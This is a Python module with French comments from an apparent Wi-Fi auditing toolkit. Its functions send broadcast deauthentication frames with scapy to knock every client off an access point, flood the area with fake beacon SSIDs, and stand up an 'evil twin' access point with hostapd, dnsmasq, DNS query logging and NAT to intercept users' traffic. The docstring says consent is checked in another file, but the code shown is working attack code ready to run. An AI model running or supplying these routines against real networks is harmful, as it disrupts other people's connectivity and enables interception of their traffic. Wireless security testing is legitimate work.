"""
Émission : les trois actions qui font vraiment du bruit radio.

- déauth en rafale : éjecte tous les clients d'un réseau (utile pour capturer, ou pour
  prouver qu'un point d'accès répond) ;
- flood de balises : noie le voisinage sous des milliers de faux SSID ;
- jumeau (evil twin) : monte un point d'accès qui copie le nom d'un autre, avec hostapd,
  dnsmasq et NAT vers la vraie sortie internet.

Ce sont les seules actions qui modifient l'état du réseau des autres : elles demandent
toutes un accord explicite côté execution.py.
"""

import os
import random
import string
import subprocess
import time

import actions
from . import plateforme

try:
    from scapy.all import Dot11, Dot11Beacon, Dot11Deauth, Dot11Elt, RadioTap, RandMAC, sendp
    SCAPY = True
except ImportError:
    SCAPY = False


def _exiger_scapy():
    if not SCAPY:
        raise actions.ActionErreur("L'émission a besoin de scapy : pip install -r requirements_wifi.txt")


def deauth_en_rafale(iface, bssid, tours=20, nombre=3):
    _exiger_scapy()
    for _ in range(int(tours)):
        sendp(RadioTap()
              / Dot11(type=0, subtype=12, addr1="ff:ff:ff:ff:ff:ff", addr2=bssid, addr3=bssid)
              / Dot11Deauth(reason=7),
              iface=iface, count=nombre, inter=0.05, verbose=False)
        time.sleep(0.3)
    return tours * nombre


def flood_balises(iface, duree=30, prefixe="FreeWiFi"):
    _exiger_scapy()
    fin = time.time() + int(duree)
    emises = 0
    while time.time() < fin:
        ssid = prefixe + "-" + "".join(random.choices(string.digits, k=4))
        paquet = (RadioTap()
                  / Dot11(type=0, subtype=8, addr1="ff:ff:ff:ff:ff:ff",
                          addr2=str(RandMAC()), addr3=str(RandMAC()))
                  / Dot11Beacon(cap=0x0411)
                  / Dot11Elt(ID=0, info=ssid)
                  / Dot11Elt(ID=1, info=b"\x82\x84\x8b\x96")
                  / Dot11Elt(ID=3, info=b"\x06"))
        sendp(paquet, iface=iface, verbose=False)
        emises += 1
        time.sleep(0.05)
    return emises


def jumeau(iface, ssid, canal, amont):
    """Monte l'AP jumeau. Renvoie (processus hostapd, dossier de travail) ; l'appelant l'arrête."""
    if plateforme.systeme() != "linux":
        raise actions.ActionErreur("Le jumeau demande hostapd : Linux uniquement (WSL ou machine Linux).")
    for outil in ("hostapd", "dnsmasq", "iptables"):
        if not __import__("shutil").which(outil):
            raise actions.ActionErreur("Outil manquant pour le jumeau : " + outil + ".")

    dossier = plateforme.dossier_audits() / "jumeau"
    dossier.mkdir(parents=True, exist_ok=True)
    hostapd = dossier / "hostapd.conf"
    hostapd.write_text(
        "interface=" + iface + "\ndriver=nl80211\nssid=" + ssid + "\nhw_mode=g\nchannel=" + str(canal) + "\n"
        "wmm_enabled=1\nauth_algs=1\nignore_broadcast_ssid=0\n", encoding="utf-8")

    dnsmasq = dossier / "dnsmasq.conf"
    dnsmasq.write_text(
        "interface=" + iface + "\ndhcp-range=10.66.0.10,10.66.0.200,12h\ndhcp-option=3,10.66.0.1\n"
        "dhcp-option=6,10.66.0.1\nserver=1.1.1.1\nlog-queries\n", encoding="utf-8")

    plateforme.radio(iface).mode_point_acces()
    plateforme._lancer(["ip", "addr", "add", "10.66.0.1/24", "dev", iface], verifier=False)
    plateforme._lancer(["sysctl", "-w", "net.ipv4.ip_forward=1"], verifier=False)
    if amont:
        plateforme._lancer(["iptables", "-t", "nat", "-A", "POSTROUTING", "-o", amont, "-j", "MASQUERADE"],
                           verifier=False)
    subprocess.Popen(["dnsmasq", "-C", str(dnsmasq), "--no-daemon"],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(0.5)
    processus = subprocess.Popen(["hostapd", str(hostapd)])
    return processus, dossier